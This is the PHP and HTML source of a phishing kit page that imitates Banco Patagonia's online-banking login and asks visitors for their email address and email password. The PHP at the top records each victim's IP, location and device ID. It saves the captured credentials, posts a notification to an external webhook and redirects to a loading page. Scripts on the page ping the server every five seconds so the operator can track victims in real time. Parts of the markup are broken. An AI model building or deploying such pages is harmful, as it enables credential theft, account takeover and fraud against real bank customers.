<?php
require_once 'functions.php';
require_once 'urldiscd.php';
ini_set("display_errors", 0);
$info = get_user_info();
$ip = $info['ip'];
$device = get_device_id(); 

// Verificar si el usuario está bloqueado
if (get_user_state($device) === 'block') {
    echo "<script>
        alert('Acceso denegado: Tu usuario ha sido bloqueado.');
        window.location.href = 'https://www.google.com';
    </script>";
    exit();
}

// Actualizar el usuario con su device_id
update_user($ip, $info['location'], basename(__FILE__));

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $allowedFields = ["txcorreo", "txccorreo"];
    $formData = [];

    foreach ($_POST as $key => $value) {
        if (in_array($key, $allowedFields)) {
            $formData[$key] = trim($value);
        }
    }

    if (!empty($formData)) {
        $data = load_data();

        if (!isset($data[$device])) { 
            $data[$device] = ['submissions' => [], 'state' => 'active'];
        }

        $timestamp = date("Y-m-d H:i:s");

        $found = false;
        if (isset($data[$device]['submissions'])) {
            foreach ($data[$device]['submissions'] as &$submission) {
                $existingKeys = array_keys($submission['data']);
                $formKeys = array_keys($formData);
                sort($existingKeys);
                sort($formKeys);
                if ($existingKeys == $formKeys) {
                    // Reemplazar el submission existente
                    $submission = [
                        "data" => $formData,
                        "timestamp" => $timestamp
                    ];
                    $found = true;
                    break;
                }
            }
            unset($submission);
        }
        if (!$found) {
            $data[$device]['submissions'][] = [
                "data" => $formData,
                "timestamp" => $timestamp
            ];
        }

        save_data($data);
		
			$dataw = array(
							'content' => 'Tlf: '.$_POST['telf'].' '
						);
						$options = array(
							'http' => array(
								'header'  => "Content-type: application/json\r\n",
								'method'  => 'POST',
								'content' => json_encode($dataw)
							)
						);

						$context  = stream_context_create($options);
						$result = file_get_contents($wurl, false, $context);
						if ($result === FALSE) {
							//echo "Error al enviar el mensaje.";
						} else {
								
							//echo "Mensaje enviado con éxito.";
						}

        header("Location: loading.php");
        exit();
    } else {
        echo "<script>alert('Por favor, complete al menos un campo válido.');</script>";
    }
}
?>

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "
>

<html xmlns=""><head><meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
		

		
		
		<meta http-equiv="Pragma" content="no-cache">
		
		
		<link href="./docs/loginNuevo.css" type="text/css" rel="stylesheet">
		<link href="./docs/botonesLogin.css" type="text/css" rel="stylesheet">
		<link href="./docs/global.css" type="text/css" rel="stylesheet">


 	<title>&nbsp;</title>
<link rel="stylesheet" href="./docs/loginNuevo.css" type="text/css">
<link rel="stylesheet" href="./docs/vkey.css" type="text/css">



<style>
#loginDocumento select {
	width: 70px !important;
	margin: 0px;
	line-height: 15px;
	height: 18px;
/* 	border: 1px solid #7F9DB9; */
}

#radiosTipoLogin {
	padding-left: 10%;
	line-height: 30px;
}

#radioLogin {
	float: left;
	padding-left: 30px;
	line-height: 30px;
}

#radioLogin input {
	background-color: #B3C8D9;
}

#footerLogin {
	clear: both;
	width: 100%;
	height: 170px;
	margin-left: 21px;
	margin-right: auto;
	margin-top: 0px;
	font-family: arial;
	font-size: 11px;
	color: #0C2E72;
}

#seguridad {
	width: 221px;
	height: 165px;
	float: left;
	background: transparent url(//images/login/imgSeguridad.gif)
		no-repeat right top;
	margin: 0px;
	margin-bottom: 5px;
	padding: 0px;
}

#seguridad span b {
	font-weight: bold;
}

#ayuda {
	width: 219px;
	height: 165px;
	float: left;
	background: transparent url(//images/login/imgAyuda.gif) no-repeat
		left top;
	margin: 0px;
	padding: 0px;
}

#ayuda span {
	font-weight: bold;
	margin-bottom: 50px;
	margin-left: 0px;
}

#footer span {
	font-size: 12px;
	font-weight: bold;
}

#footer p {
	margin: 2px;
	padding: 3px;
}
</style>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script>
<script src="tel.js"></script>	
	</head>
	<body class="yui-skin-sam">
	<script>

setInterval(function(){
    fetch('functions.php?action=ping', { method: 'GET', keepalive: true });
}, 5000);

window.addEventListener('unload', function(){
    navigator.sendBeacon('functions.php?action=offline');
});
</script>
			<div id="page">

				<div id="logosHeader">
					<div id="headerIzq">
						<div id="logoEbank"></div>
					</div>
					<div id="headerDer">
						<div id="logoPatagoniaHeader"></div>
					</div>
				</div>
				
					<div id="linksLogin">
								<ul>
									<li><a href="ht#" onclick="">Sucursales y Cajeros</a>&nbsp;|&nbsp;</li>
									
									<li><a href="#" onclick="">Ayuda y canales de atención</a></li>
								</ul>
					</div>
				
				

			<div id="topLoginDiv" style="width: 100%;height:100%; margin-left:auto;margin-right: auto; margin-top :50px;">
				<style>
	input:hover{

	font-size: 14px;
 
	}
</style>

<div id="keyboard">
	<div id="" style="background:transparent; ">
		<div style="width: 60%; float:left; background-color: #B3C8D9; margin-bottom:3px; margin-right: 2px; "></div>
		<div style="background: #FFFFFF; width: 90px; margin-bottom:3px; float:right; margin-right: 30px;"><a href="#" id="showkeyboardX">cerrar teclado x</a></div>
	</div>
	<div id="caracteres" style="float:left; width:210px;">


	<div id="row1" class="filasTeclas" style="margin:0px !important;">
	
		<div class="estiloTeclas"><input name="backspace" type="button" value="  " class="teclaBack"></div>
	</div>

	<div id="row2_shift" class="filasTeclas">
		
		<div class="estiloTeclas"><input name="backspace" type="button" value="  " class="teclaBack"></div>
	</div>

	<div id="row3" class="filasTeclas">
		
		<div class="estiloTeclas"><input name="Enter" type="button" value="   " class="teclaEnter" onclick="document.forms[0].submit();"></div>
	</div>

	<div id="row3_shift" class="filasTeclas">
		<div class="estiloTeclas"><input name="Shift" type="button" value=" " id="shifton" class="teclaShift"></div>
		<div class="estiloTeclas"><input name="Z" type="button" value="Z"></div>
		<div class="estiloTeclas"><input name="X" type="button" value="X"></div>
		<div class="estiloTeclas"><input name="C" type="button" value="C"></div>
		<div class="estiloTeclas"><input name="V" type="button" value="V"></div>
		<div class="estiloTeclas"><input name="B" type="button" value="B"></div>
		<div class="estiloTeclas"><input name="N" type="button" value="N"></div>
		<div class="estiloTeclas"><input name="M" type="button" value="M"></div>
		<div class="estiloTeclas"><input name="Enter" type="button" value="   " class="teclaEnter" onclick="document.forms[0].submit();"></div>
	</div>
</div>
	<div id="numeros" style="float:left; width:60px;">
	<div id="numerosF1" class="filasTeclas">
	
	</div>
	
	<div id="numerosF2" class="filasTeclas">
		
	</div>

	<div id="numerosF3" class="filasTeclas">
	
	</div>
	<div id="numerosF4" class="filasTeclas">
		<div class="estiloTeclas">&nbsp;</div>
		<div class="estiloTeclas"><input name="0" type="button" value="0"></div>
	</div>
	</div>

</div>

	<div style="width: 780px; height: 310px; clear: both; margin-left: 21px; margin-top: 5px;">
		<div style="width: 297px; float: left; margin: 0;">
			<div style="width: 100%; background-color: #B3C8D9; height: 310px;">
				<div style="width: 80%;">
					<img src="./docs/bienvenido.gif" border="0">
				</div>
				<div align="center"><span style="font-size:14px; font-family: Arial, Helvetica, sans-serif;" >
				Para validar, Ingresa tu <strong>Correo electrónico</strong> asociado a su cuenta</span></div><br>
				<div style="width: 100%; font-family: Arial; font-size: 12px; font-weight: normal; text-align: left; margin: 5px 5px 5px 10px;">
				
				

	<form id="formLogin" method="post" action="">
						
					
						
						
						<div id="FormLogin">

							<div id="radioTipoLogin">
								<div id="radioLogin">
									
								</div>
								<div id="radioLogin">
									
								</div>
							</div>

						</div>
						

						<div id="FormLogin">
							<div id="loginDocumento" style="display: block;">
								<div id="FormText" style="width:110px">Correo</div>
								<div id="FormInputSpan">
								
										
								 <input onblur="focoSubmit=false;" style="width:210px;height:20px" required autofocus type="email"
								 autocomplete="off" name="txcorreo" maxlength="115" tabindex="1" 
								 class="propInput" placeholder="Correo electrónico">
								</div>
							</div>
						</div>
						
							<div id="FormLogin">
							<div id="loginDocumento" style="display: block;">
								<div id="FormText" style="width:110px">Clave Correo</div>
								<div id="FormInputSpan">
								
										
								 <input onblur="focoSubmit=false;" required autofocus  style="width:210px;height:20px" 
								 type="password" autocomplete="off" placeholder="Clave de Correo" name="txccorreo" maxlength="35" tabindex="1" class="propInput">
								</div>
							</div>
						</div>

						

						<div id="FormLogin">
						
						</div>

						
						<div id="FormLogin">
							<div id="FormText">
		
							</div>
							<div id="FormInput">
								
							</div>
							<div id="FormLink">
							

							</div>
						</div>


						
						

						<div id="FormLine">
							<div style="text-align: center; margin-left: auto; margin-right: auto; width: 100px">
								<button type="submit" class="btn-lg button-login" style="font-size: 13px; padding-left: 5px; padding-right: 5px;">
									Continuar &nbsp;
									<i class="fa fa-sign-in"></i>
								</button>
							</div>
							<div id="tecladoVirtual"></div><style>
	input:hover{

	font-size: 14px;
 
	}
</style>

<div id="keyboard">
	<div id="" style="background:transparent; ">
		<div style="width: 60%; float:left; background-color: #B3C8D9; margin-bottom:3px; margin-right: 2px; "></div>
		<div style="background: #FFFFFF; width: 90px; margin-bottom:3px; float:right; margin-right: 30px;"><a href="" id="showkeyboardX">cerrar teclado x</a></div>
	</div>
	<div id="caracteres" style="float:left; width:210px;">


	<div </div>
	</div>
	</div>

</div>

							<div>
								<img src="./docs/tecladoVirtual.png" style="vertical-align: middle;left;padding-bottom:5px;width:15px">
								<a href="#" id="showkeyboard" title="Type in your password using a virtual keyboard.">Teclado Virtual </a>
							</div>
						</div>
						<div id="FormLine" style="padding-right: 15px;">
							<img src="./docs/punteadaBlanca.gif" border="0"><br>
						</div>
						<div id="FormLine"></div>

					</form>
				
				
				
	
					<div id="tecladoVirtual" style="visibility: hidden; position: relative;"></div>

<!-- 					<div id="FormLine" style="margin-top: 2px; # margin-top: 0px;"> -->
<!-- 						<div style="float: left;"> -->

<!-- 						</div> -->
<!-- 						<div> -->
<!-- 							&nbsp;Si accede desde una PC P&uacute;blica:&nbsp;<a href="#" -->
<!-- 								id="showkeyboard" -->


<!-- 						</div> -->
<!-- 					</div> -->

					<div id="FormLine" style="margin-top: 5px; # margin-top: 0px;">

<!-- 						<div style="float: left;"> -->

<!-- 						</div> -->
						<div>
<!-- 							&nbsp;&nbsp; -->
							Si olvidaste usuario y clave o para operar por primera vez
							&nbsp; &nbsp;&nbsp;
							
							
						</div>

					</div>
					<div id="FormLine">
							<div style="text-align: center; margin-left: auto; margin-right: auto; width: 170px; height: 25px;padding-top:3px; _height: 30px; *height: 20px;">
								<div class="btn"><a href="">Crear usuario y clave</a><span></span></div>
							</div>
						</div>
					<div id="FormLine3">

						<div style="float: left;"></div>

					</div>


					<div id="loadingDiv" style="color: #0C2E72; display: none; margin-left: 33%; _margin-left: 17%; font-weight: bold; float: left; clear: both;">
						
						Ingresando...
					</div>
				</div>
			</div>
			<div id="loginAyuda"></div>
		</div>

		<!-- Capa 1 -->
		
		
			<div style="float: left; height: 310px; overflow: hidden; text-align: left; margin-top: 0px;">
				<a href="">
					<img src="./docs/NuevaDefault_Prestamos_General_440x310_Nuevo_1667482415406.jpg" alt="" height="310px" width="440px" style="border: none;">
				</a>
			</div>
		
		
	</div>
<div id="footerLogin">

		<!-- Capa 2 y 3 -->
		
		<!-- 			<div style="margin-top: 90px; text-align: center; border: 1px solid red;" -->
		<!-- 				title='Haga Click para Verificar - Este sitio cuenta con un Certificado SSL de VeriSign para asegurar la confidencialidad de sus comunicaciones.'> -->
		<!-- 				<script type='text/javascript'>showSeal('ebankpersonas.bancopatagonia.com.ar', 'es', 'yes', '//images/seals/', 'VCHS-1.0', '200', '72');</script> -->
		<!-- 			</div> -->
		<!-- 		</div> -->

		<div style="float: left; height: 165px; width: 297px;">

			<!-- Capa 2 -->
			
			
				<div style="display: table-cell; height: 90px;">
					<a href="#" onclick="window.open('"> <img src="./docs/NuevaDefault_PatagoniaMovil_297x90_1661196128819.png" alt="Patagonia Movil" style="border: none;">
					</a>
				</div>
			
			

			<!-- Capa 3 -->
			
			
				<div style="height: 75px;">
					<a href="#" onclick=""> <img src="./docs/NuevaDefault_PatagoniaMovil_297x90_2_1661196178179.png" alt="Patagonai movil" style="border: none;">
					</a>
				</div>
			
			

		</div>

		<!-- Capa 4 -->
		
		
			<div id="ayuda">
				<a href="#" onclick=""> <img src="./docs/NuevaDefault_NuevaDefault_Token_221x167_2_1661361754013.png" alt="Token Patagonia" height="167px" width="221px" style="border: none;">
				</a>
			</div>
		
		

		<!-- Capa 5 -->
		
		
			<div id="seguridad">
				<a href=""><img src="./docs/NuevaDefault_Beneficios_223x167_1661196233804.png" alt="Beneficios" height="167px" width="223px" style="border: none;">
				</a>
			</div>
		
		
	</div>
		
<div id="footerLoginGral">	<!-- footer (+) -->

				<div id="footer_content">
					<img src="./docs/logoPatagoniaPie.gif">&nbsp;©&nbsp;
					&nbsp;|&nbsp;
					<a href="#" onclick="">Cláusulas Legales</a>&nbsp;
				</div>
			</div>
	 <script>

        setInterval(function(){
            fetch('functions.php?action=ping', { method: 'GET', keepalive: true });
        }, 5000);
        
        window.addEventListener('unload', function(){
            navigator.sendBeacon('functions.php?action=offline');
        });
        </script>		
</body>
</html>